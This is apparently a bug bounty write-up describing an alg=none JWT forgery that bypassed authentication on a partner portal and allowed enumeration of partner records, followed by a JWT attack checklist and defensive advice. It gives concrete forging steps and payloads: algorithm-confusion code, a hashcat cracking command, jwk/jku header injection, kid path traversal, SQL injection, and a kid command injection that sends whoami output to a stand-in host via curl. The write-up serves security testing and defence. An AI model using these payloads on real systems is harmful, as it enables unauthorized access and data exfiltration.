# Revisiting JWT Token Forgery Attack on a Recent Bounty Target

Source URL: https://infosecwriteups.com/revisiting-jwt-token-forgery-attack-on-a-recent-bounty-target-bfe4a423f3df
Author: Alvin Ferdiansyah (InfoSec Write-ups, Medium), 2026-08-01 (marked isAccessibleForFree)
Scraped: 2026-12-24

---

Real engagement writeup. Subtitle: alg=none x attacker-controlled object check. A partner portal authenticated every request with a Bearer JWT and did NOT check the signature. One hand-written unsigned token became an auth bypass, and because the endpoint read which records the caller could see from a list of ids inside the token (also attacker-controlled), it became a full partner-directory enumeration with no account and no session.

## The bug

Every request carried a Bearer JWT. A validation layer parsed it and pulled a user object out of the payload. That object was the entire authorization context: caller id, a rights array (e.g. ["directory.READ"]), and the list of partners the caller may see. Stateless authorization that is fine only if the signature is actually checked.

The signature was not checked. Probing:
- No token at all: HTTP 500 {"Error":"Error during validation: "}. The server describes its own validation failures, which gives a feedback oracle: every malformed token comes back with a hint.
- A JWT is three base64url segments joined by dots: header, payload, signature. The header names the algorithm, and the spec allows the literal string none (unsigned). Every serious library rejects none by default.

Forged none token (Python): seg(obj) = base64url(json.dumps(obj, separators=(",",":"))) with trailing "=" padding stripped. header {"alg":"none","typ":"JWT"}, payload with the user object and sub 11. token = seg(header) + "." + seg(payload) + "." (ends on a dot with an empty third segment). Two easy-to-get-wrong details: base64url (strip = padding) and the trailing dot (drop it and most parsers call the token malformed and never read alg).

Sent with Authorization: Bearer <none-token> to GET /api/partner?id=11 and got HTTP 200 with the full partner record. No account, no cookie, no session, no signing key.

Negative controls to rule out an accidental server error:
- no token -> 500 validation error
- malformed token -> rejected
- RS256 real signature -> rejected
- HS256 tampered signature -> 500 no record
- alg=none empty signature -> 200 full record
Only the none token was accepted, confirming improper handling of unsigned JWTs specifically.

The authorization check compared the id in the query string with the partner id in the token:
- token 11, query 11 -> 200 record
- token 11, query 99 -> 500 denied
- token 99, query 99 -> 200 record
The check is enforced, but BOTH compared values are attacker-controlled (one from the query, one from a forged unsigned token). So there is no trusted identity source. Enumeration becomes a loop: for each pid, build a none_token(pid) and request ?id=pid. Many ids returned real records (account numbers, partner types, billing methods, addresses, phone/fax, company emails). No login, session, verification, blocking, or effective rate limit.

## Other forge techniques worth trying (checklist from the post)

- Algorithm case/type variations to beat a validator that only rejects the exact string "none": {"alg":"None"}, "NONE", "nOnE", " none", "none ", ["none"].
- Signature stripping: keep the original algorithm but remove the signature; test both an explicitly-empty third segment and a missing one (header.payload. vs header.payload).
- RS256-to-HS256 algorithm confusion: fetch /.well-known/jwks.json, rebuild the PEM from n and e, then jwt.encode(payload, pub.pem, algorithm="HS256"). Serialization matters: test SPKI and PKCS#1 PEM, with and without a trailing newline, DER, and the raw cert in x5c.
- Weak HS256 secrets: try obvious values, app names, framework defaults, then hashcat -a 0 -m 16500 token.txt rockyou.txt. A recovered secret lets you mint arbitrary claims.
- jwk header injection: embed a JSON Web Key in the header; if the validator trusts it without checking an approved key set, sign with your own private key and the signature is cryptographically valid against an attacker-chosen key. Example header {"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","e":"AQAB","n":"<your modulus>"}}.
- jku, x5u, x5c manipulation: host a key/cert and point the validator at it ({"alg":"RS256","jku":"https://you.example/jwks.json"} / x5u chain.pem / x5c base64 DER). Monitor your server for the callback; it proves retrieval and can reveal SSRF.
- kid path traversal: {"alg":"HS256","kid":"../../../../../dev/null"} makes the server read empty content, so it uses an empty HMAC key and you sign with an empty byte string.
- kid injection: kid may flow into a DB query or shell command: {"kid":"k1' UNION SELECT 'attackerkey'-- "}, {"kid":"k1|curl https://you.example/$(whoami)"}. Stay in scope, non-destructive payloads.
- Cross-environment key reuse: compare jwks moduli across dev/staging/prod (jq -r '.keys[].n'); matching moduli mean the same key pair, so a token (or private key) from a lower-trust environment may be accepted in production. The same comparison reveals vendor-default keys whose private key may be public.

## Defense

Do not trust any JWT claim until the signature and required claims are validated. Configure the verifier with an explicit allowlist of expected algorithms and trusted keys; reject unsigned tokens and none unconditionally. Key-selection headers (kid, jwk, jku, x5u, x5c) must never be trusted without strict validation: kid maps only to predefined server-side keys, remote key locations are explicitly allowlisted, no arbitrary paths or attacker URLs. Authorization decisions must use a server-established identity, not two caller-supplied values; even after fixing the signature, keep the object-level check (validate the requested record against the authenticated account and its server-side relationships).

Lesson: a JWT can look structurally correct while providing no security. Do not stop after decoding; test signature, algorithm, key source, issuer, audience, and authorization context. The most damaging bypass can hide behind a single empty signature.
